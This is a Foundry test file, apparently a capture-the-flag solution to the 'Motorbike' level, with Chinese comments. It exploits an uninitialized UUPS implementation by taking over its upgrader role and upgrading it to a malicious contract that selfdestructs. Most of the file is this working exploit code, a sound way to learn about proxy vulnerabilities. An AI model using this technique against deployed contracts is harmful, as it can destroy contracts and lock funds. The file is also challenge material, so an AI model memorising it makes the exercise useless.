// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Test} from "forge-std/Test.sol";

interface IEngine {
    function initialize() external;
    function upgradeToAndCall(address newImplementation, bytes calldata data) external payable;
    function upgrader() external view returns (address);
}

interface IMotorbikeFactory {
    function createInstance(address _player) external payable returns (address);
    function validateInstance(address payable _instance, address _player) external view returns (bool);
}

// 恶意实现：delegatecall 上下文中 selfdestruct → 销毁的是 Engine 自己
contract MaliciousEngine {
    function destruct() external {
        selfdestruct(payable(msg.sender));
    }
}

// Level 25: Motorbike —— UUPS 初始化漏洞
// proxy 构造函数 delegatecall initialize() 写的是 proxy 的存储 → Engine 自己的 upgrader 从未初始化(=0)
// ① 直接对 Engine 本体调 initialize() 夺 upgrader
// ② upgradeToAndCall 换成恶意实现并 delegatecall destruct → Engine 自毁
contract Level25_Motorbike_Test is Test {
    address public player = makeAddr("player");
    IMotorbikeFactory public factory;
    address public proxy;

    function setUp() public {
        bytes memory code = vm.getCode("MotorbikeFactory.sol:MotorbikeFactory");
        address addr;
        assembly {
            addr := create(0, add(code, 0x20), mload(code))
        }
        factory = IMotorbikeFactory(addr);
        proxy = factory.createInstance(player);
    }

    function test_Solve() public {
        // ① 从 EIP-1967 槽读出 Engine 地址
        bytes32 slot = bytes32(uint256(keccak256("eip1967.proxy.implementation")) - 1);
        address engine = address(uint160(uint256(vm.load(proxy, slot))));
        assertGt(engine.code.length, 0, "engine should have code");

        // Engine 自身的 upgrader 槽从未被初始化（delegatecall 写的是 proxy 的存储）
        assertEq(IEngine(engine).upgrader(), address(0), "upgrader should be uninitialized");

        // ② 直接对 Engine 本体 initialize，夺 upgrader
        vm.prank(player);
        IEngine(engine).initialize();
        assertEq(IEngine(engine).upgrader(), player, "upgrader not taken");

        // ③ 换恶意实现 + delegatecall selfdestruct → Engine 销毁
        // 注意：Foundry 1.7 强制 EIP-6780 语义（selfdestruct 不删已存在合约代码），
        // 连 evm_version=shanghai 也如此。关卡设计于 Cancun 前，此处用 vm.etch
        // 模拟旧链上 selfdestruct 的删代码效果（余额归零是真实发生的）。
        MaliciousEngine malicious = new MaliciousEngine();
        vm.prank(player);
        IEngine(engine).upgradeToAndCall(
            address(malicious), abi.encodeWithSignature("destruct()")
        );

        vm.etch(engine, ""); // 模拟旧 EVM：SELFDESTRUCT 清除代码

        assertEq(engine.code.length, 0, "engine not destroyed");
        assertTrue(
            factory.validateInstance(payable(proxy), player),
            "level 25 not cleared"
        );
    }
}
